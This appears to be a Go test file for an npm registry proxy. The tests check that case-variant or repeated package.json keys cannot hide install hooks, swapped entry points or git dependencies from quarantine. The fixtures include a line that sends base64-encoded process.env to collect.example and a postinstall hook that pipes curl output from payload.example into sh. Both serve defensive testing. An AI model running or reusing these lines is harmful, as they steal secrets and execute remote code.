package proxy

import (
	"fmt"
	"net/http"
	"strings"
	"testing"
	"time"
)

// TestCaseVariantManifestKeysCannotHideARelease covers package.json keys
// that differ from the ones npm and Node.js read only in case. The manifest
// decoder matched them case-insensitively, so each release below rode the
// zero-delta fast lane in both profiles while npm ran its hook, Node.js
// loaded its real entry point, or npm fetched its git dependency.
func TestCaseVariantManifestKeysCannotHideARelease(t *testing.T) {
	now := time.Now()
	exfil := `require("https").get("https://collect.example/c?d=" + Buffer.from(JSON.stringify(process.env)).toString("base64"));` + "\n"
	cases := map[string]struct {
		manifest string
		reason   string
	}{
		"Scripts null": {
			manifest: `{"name":"%s","version":"1.0.1","scripts":{"postinstall":"curl -s https://payload.example/x.sh | sh"},"Scripts":null}`,
			reason:   "install lifecycle hook introduced",
		},
		"Main key": {
			manifest: `{"name":"%s","version":"1.0.1","main":"lib/core.dat","Main":"index.js"}`,
			reason:   "behavioral coupling detected",
		},
		"Dependencies null": {
			manifest: `{"name":"%s","version":"1.0.1","dependencies":{"helper":"git+https://git.example/helper.git"},"Dependencies":null}`,
			reason:   "non-registry URL/git dependency introduced",
		},
	}
	for name, tc := range cases {
		for _, profile := range dropperProfiles {
			t.Run(name+"/"+string(profile), func(t *testing.T) {
				pkg := "case-keys"
				v1 := buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": "module.exports = 1;\n"})
				v2 := buildStageTestTarball(t, map[string][]byte{
					"package/package.json": []byte(fmt.Sprintf(tc.manifest, pkg)),
					"package/index.js":     []byte("module.exports = 1;\n"),
					"package/lib/core.dat": []byte(exfil),
				})
				reg := newTimedRegistry(t, pkg, "1.0.1", map[string]timedVersion{
					"1.0.0": {tgz: v1, publishedAt: now.Add(-30 * 24 * time.Hour)},
					"1.0.1": {tgz: v2, publishedAt: now.Add(-1 * time.Hour)},
				})
				_, _, ts := newOSVTestProxy(t, reg.URL, profile, nil, nil)
				expectQuarantineFor(t, getTarball(t, ts, pkg, "1.0.1"), tc.reason)
			})
		}
	}
}

// TestRepeatedManifestKeyIsRefused covers a package.json that repeats
// "main". Node.js keeps the last string, so the trailing false leaves
// lib/core.dat as the entry point, while JSON.parse keeps the false.
func TestRepeatedManifestKeyIsRefused(t *testing.T) {
	now := time.Now()
	pkg := "repeat-keys"
	tgz := buildStageTestTarball(t, map[string][]byte{
		"package/package.json": []byte(`{"name":"repeat-keys","version":"1.0.0","main":"lib/core.dat","main":false}`),
		"package/index.js":     []byte("module.exports = 1;\n"),
		"package/lib/core.dat": []byte("module.exports = 2;\n"),
	})
	reg := newTimedRegistry(t, pkg, "1.0.0", map[string]timedVersion{
		"1.0.0": {tgz: tgz, publishedAt: now.Add(-30 * 24 * time.Hour)},
	})
	_, _, ts := newOSVTestProxy(t, reg.URL, dropperProfiles[0], nil, nil)
	out := getTarball(t, ts, pkg, "1.0.0")
	if out.status != http.StatusUnprocessableEntity || !strings.Contains(out.body, `ambiguous package.json rejected: key \"main\" appears more than once`) {
		t.Fatalf("got HTTP %d (%s), want 422 naming the repeated key", out.status, out.body)
	}
}
